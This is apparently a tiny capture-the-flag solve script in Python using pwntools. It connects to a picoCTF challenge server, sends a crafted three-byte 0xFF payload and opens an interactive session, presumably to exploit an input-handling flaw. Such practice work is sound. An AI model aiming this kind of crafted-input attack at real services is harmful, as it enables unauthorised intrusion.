from pwn import *
p = remote('lonely-island.picoctf.net', 51128)
p.sendline(b'\xff\xff\xff')
p.interactive()

